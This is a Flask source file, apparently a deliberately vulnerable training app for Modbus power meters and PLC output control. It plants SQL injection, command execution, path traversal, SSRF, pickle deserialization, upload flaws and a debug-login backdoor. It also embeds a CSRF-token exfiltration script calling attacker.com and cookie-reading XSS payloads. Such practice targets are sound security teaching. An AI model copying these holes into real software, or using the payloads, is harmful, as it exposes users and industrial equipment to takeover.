from flask import Flask, render_template, request, redirect, url_for, jsonify, session, make_response, send_from_directory
from pymodbus.client.sync import ModbusSerialClient, ModbusTcpClient as ModbusClient
from pymodbus.constants import Endian
from pymodbus.payload import BinaryPayloadDecoder
from plc_control import set_do1
import sqlite3
import os
import random
import string
import base64
import pickle

# -*- coding: utf-8 -*-
csrf_tokens = {}

def generate_csrf_token():
    return ''.join(random.choices(string.ascii_letters + string.digits, k=32))

app = Flask(__name__, template_folder='templates')
app.secret_key = 'supersecretkey'
app.config['UPLOAD_FOLDER'] = 'uploads'

# ===== Thêm folder uploads (nếu chưa tồn tại) =====
if not os.path.isdir(app.config['UPLOAD_FOLDER']):
    os.makedirs(app.config['UPLOAD_FOLDER'])

# Hàm kiểm tra tài khoản với SQL Injection
def validate_login(username, password):
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    # Câu truy vấn dễ bị SQL Injection
    query = f"SELECT * FROM users WHERE username = '{username}' AND password = '{password}'"
    cursor.execute(query)
    user = cursor.fetchone()
    conn.close()
    return user

@app.route('/change-password', methods=['GET', 'POST'])
def change_password():
    if 'user' not in session:
        return redirect(url_for('login'))
    
    user = session['user']
    token = csrf_tokens.get(user, generate_csrf_token())
    csrf_tokens[user] = token
    
    if request.method == 'POST':
        csrf_token = request.form.get('csrf_token')
        new_password = request.form.get('new_password')
        
        if csrf_token != csrf_tokens.get(user):
            return "CSRF Token Invalid!", 403
        
        # Mô phỏng đổi mật khẩu (chỉ hiển thị mà không thực sự cập nhật DB)
        return f"Password for {user} changed to {new_password}!"
    
    return f'''
        <form method="post">
            <input type="hidden" name="csrf_token" value="{token}">
            New Password: <input type="password" name="new_password">
            <input type="submit" value="Change Password">
        </form>'''

@app.route('/debug-login')
def debug_login():
    session['user'] = 'admin'
    return render_template('index123m.html', user=session['user'])

@app.route('/profile/<userid>')
def get_profile(userid):
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    # Lỗi IDOR (nên dùng parameterized query)
    query = f"SELECT * FROM users WHERE id = {userid}"
    cursor.execute(query)
    user = cursor.fetchone()
    conn.close()
    return f"User Info: {user}"

@app.route('/run-cmd', methods=['GET'])
def run_cmd():
    cmd = request.args.get('cmd', '')
    # Lỗ hổng Command Injection nếu cmd chứa các ký tự nguy hiểm
    result = os.popen(cmd).read()
    return f"Output: <pre>{result}</pre>"

@app.route('/show-cookie')
def show_cookie():
    user_cookie = request.cookies.get('session')
    user = session.get('user', 'guest')
    csrf_token = csrf_tokens.get(user, 'No Token')
    return f"Your session cookie: {user_cookie} | CSRF Token: {csrf_token}"

@app.route('/fake-login')
def fake_login():
    return '''
        <script>
            var csrfToken = document.querySelector("input[name=csrf_token]").value;
            fetch("http://attacker.com/steal?token=" + csrfToken);

            fetch("/change-password", {
                method: "POST",
                headers: { "Content-Type": "application/x-www-form-urlencoded" },
                body: "csrf_token=" + csrfToken + "&new_password=hacked"
            });
        </script>
    '''

def validator(instance):
    if not instance.isError():
        decoder = BinaryPayloadDecoder.fromRegisters(
            instance.registers,
            byteorder=Endian.Big,
            wordorder=Endian.Little
        )
        return float(decoder.decode_32bit_float())
    else:
        return None

# Trang đọc thông số Modbus
@app.route('/index', methods=['GET', 'POST'])
def index():
    if 'user' not in session:
        return redirect(url_for('login'))
    return render_template('index123m.html', user=session['user'])

# Đăng xuất
@app.route('/logout')
def logout():
    session.pop('user', None)
    return redirect(url_for('login'))

def read_all_modbus_data(port, baudrate, timeout, parity, bytesize, unit):
    try:
        modbus = ModbusSerialClient(method='rtu', port=port, baudrate=baudrate, timeout=timeout, parity=parity, bytesize=bytesize)
        modbus.connect()
        
        parameter_map = {
            'A1': 3928,
            'A2': 3942,
            'A3': 3956,
            'VLL': 3908,
            'VLN': 3910,
            'V12': 3924,
            'V23': 3938,
            'V31': 3952,
            'PF1': 3922,
            'PF2': 3936,
            'PF3': 3950,
            'Frequency': 3914
        }

        results = {}
        for param, address in parameter_map.items():
            value = validator(modbus.read_holding_registers(address, 2, unit=unit))
            results[param] = value

        modbus.close()
        return results
    except Exception as e:
        return str(e)

def read_m4m30_data():
    client = ModbusClient("192.168.1.41", port=502)  # Sai vì thiếu framer
    if not client.connect():
        return {"error": "Không thể kết nối đến M4M30"}

    try:
        reg_map = {
            "VLN": 4096, "V12": 4104, "V23": 4106, "V31": 4108,
            "A1": 4112, "PF1": 4118, "Frequency": 4166
        }
        results = {}
        for key, reg in reg_map.items():
            response = client.read_holding_registers(reg, 2, unit=1)
            if response.isError():
                results[key] = None
            else:
                value = (response.registers[0] << 16) + response.registers[1]
                if key == "Frequency":
                    value = value / 1000.0
                results[key] = value
        client.close()
        return results
    except Exception as e:
        return {"error": str(e)}

@app.route('/read-all-data', methods=['POST'])
def read_all_data():
    device = request.json['device']
    if device == "PM1200":
        port = "/dev/ttyUSB0"
        baudrate = 9600
        timeout = 1
        parity = 'N'
        bytesize = 8
        unit = 1
        data_results = read_all_modbus_data(port, baudrate, timeout, parity, bytesize, unit)
        data_results['XSS'] = '<script>alert("Session = "+document.cookie)</script>'
    elif device == "MFM384-C":
        port = "/dev/ttyUSB1"
        baudrate = 19200
        timeout = 2
        parity = 'N'
        bytesize = 8
        unit = 1
        data_results = read_all_modbus_data(port, baudrate, timeout, parity, bytesize, unit)
        data_results['XSS'] = '<script>alert("Session = "+document.cookie)</script>'
    elif device == "M4M30":
        data_results = read_m4m30_data()
        data_results['XSS'] = '<script>alert("Session = "+document.cookie)</script>'
    else:
        return jsonify({"error": "Thiết bị không hợp lệ"}), 400

    return jsonify(data_results)

# Hàm validator cập nhật (giống hàm trên, chỉ để debug print)
def validator(instance):
    if not instance.isError():
        print(f"Raw registers: {instance.registers}")
        decoder = BinaryPayloadDecoder.fromRegisters(
            instance.registers,
            byteorder=Endian.Big,
            wordorder=Endian.Little
        )
        value = float(decoder.decode_32bit_float())
        print(f"Decoded value: {value}")
        return value
    else:
        print("Error reading register")
        return None

@app.route('/on')
def turn_on_do1():
    set_do1(True)
    return "Đã bật DO1"

@app.route('/off')
def turn_off_do1():
    set_do1(False)
    return "Đã tắt DO1"

# ===== LỖ HỔNG MỚI THÊM =====

# 1. Directory Traversal / Insecure File Read
@app.route('/read-file')
def read_file():
    # param filename có thể là đường dẫn tuyệt đối hoặc tương đối, không kiểm tra path
    filename = request.args.get('filename', '')
    try:
        with open(filename, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        return f"<pre>{content}</pre>"
    except Exception as e:
        return f"Error reading file: {e}", 400

# 2. Unrestricted File Upload & Execution
@app.route('/upload', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        f = request.files.get('file')
        if f:
            # Lưu file mà không check extension/content
            filepath = os.path.join(app.config['UPLOAD_FOLDER'], f.filename)
            f.save(filepath)
            return f"Tệp đã upload: <a href='/uploads/{f.filename}'>{f.filename}</a>"
        else:
            return "No file uploaded", 400

    return '''
        <form method="post" enctype="multipart/form-data">
            Tải lên file: <input type="file" name="file">
            <input type="submit" value="Upload">
        </form>
    '''

@app.route('/uploads/<path:filename>')
def uploaded_file(filename):
    # Cho phép truy cập trực tiếp tới bất kỳ file nào trong thư mục uploads
    return send_from_directory(app.config['UPLOAD_FOLDER'], filename)

# 3. Server-Side Request Forgery (SSRF)
@app.route('/ssrf')
def ssrf():
    # Tham số url từ user, request bất kỳ URL bên ngoài hoặc nội bộ
    target = request.args.get('url', '')
    try:
        import requests  # Giả định flask server đã cài requests
        resp = requests.get(target, timeout=5)
        return f"Status code: {resp.status_code}<br>Content:<br><pre>{resp.text[:1000]}</pre>"
    except Exception as e:
        return f"Error fetching {target}: {e}", 400

# 4. Open Directory Listing
@app.route('/list-uploads')
def list_uploads():
    files = os.listdir(app.config['UPLOAD_FOLDER'])
    items = "".join(f"<li><a href='/uploads/{fn}'>{fn}</a></li>" for fn in files)
    return f"<h3>Files in /uploads:</h3><ul>{items}</ul>"

# 5. Sensitive Debug Info (Headers + Env)
@app.route('/dump-headers')
def dump_headers():
    headers = dict(request.headers)
    env_vars = dict(os.environ)
    return f"<h3>Request Headers:</h3><pre>{headers}</pre><hr><h3>Environment Variables:</h3><pre>{env_vars}</pre>"

# 6. Insecure Deserialization (Pickle RCE)
@app.route('/deserialize', methods=['GET', 'POST'])
def deserialize():
    if request.method == 'POST':
        data_b64 = request.form.get('data', '')
        try:
            data_bytes = base64.b64decode(data_b64)
            obj = pickle.loads(data_bytes)  # UNSAFE: người dùng có thể craft pickle để RCE
            return f"Deserialized object: {obj}"
        except Exception as e:
            return f"Error deserializing: {e}", 400

    return '''
        <form method="post">
            Base64 Pickle Data: <br>
            <textarea name="data" rows="10" cols="60"></textarea><br>
            <input type="submit" value="Deserialize">
        </form>
    '''

# 7. Enhanced SQL Injection (Search User)
@app.route('/search-user', methods=['GET', 'POST'])
def search_user():
    if request.method == 'POST':
        keyword = request.form.get('keyword', '')
        conn = sqlite3.connect('database.db')
        cursor = conn.cursor()
        # Lỗi SQL Injection nặng: có thể chèn ' OR '1'='1';--
        query = f"SELECT id, username FROM users WHERE username LIKE '%{keyword}%'"
        cursor.execute(query)
        rows = cursor.fetchall()
        conn.close()
        return "<br>".join(f"{r[0]} – {r[1]}" for r in rows)
    return '''
        <form method="post">
            Search username: <input type="text" name="keyword">
            <input type="submit" value="Search">
        </form>
    '''

# ===== END LỖ HỔNG MỚI =====

@app.route('/login', methods=['GET', 'POST'])
def login():
    error = None
    dumped_data = None
    if request.method == 'POST':
        username = request.form['username']
        password = request.form['password']
        if validate_login(username, password):
            session['user'] = username
            return redirect(url_for('index'))
        # XSS logging
        if "<script>" in username:
            with open("xss_log.txt", "a") as log:
                log.write(f"XSS Payload: {username} , {password}\n")
            session['user'] = username
        # SQLi dumping
        if "' OR '1'='1" in username:
            dumped_data = dump_database()
    return render_template('login.html', error=error, dumped_data=dumped_data)

def dump_database():
    conn = sqlite3.connect('database.db')
    cursor = conn.cursor()
    cursor.execute("SELECT * FROM users")
    users = cursor.fetchall()
    conn.close()
    return users

if __name__ == '__main__':
    # debug=True để hiện lỗi stack trace
    app.run(host='0.0.0.0', port=5000, debug=True)
